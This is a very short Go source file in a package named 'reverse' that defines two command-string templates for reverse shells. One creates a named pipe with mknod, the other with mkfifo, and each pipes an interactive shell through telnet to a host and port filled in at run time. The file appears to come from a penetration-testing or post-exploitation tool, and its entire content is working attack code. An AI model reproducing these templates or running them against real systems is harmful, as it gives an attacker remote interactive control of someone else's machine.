package reverse
const TelnetMknod = `cd /tmp; mknod %s p; sh -i < %s 2>&1 | telnet %s:%d > %s; rm %s;`
const TelnetMkfifo = `cd /tmp; mkfifo %s; telnet %s:%d 0<%s | sh 1>%s; rm %s;`
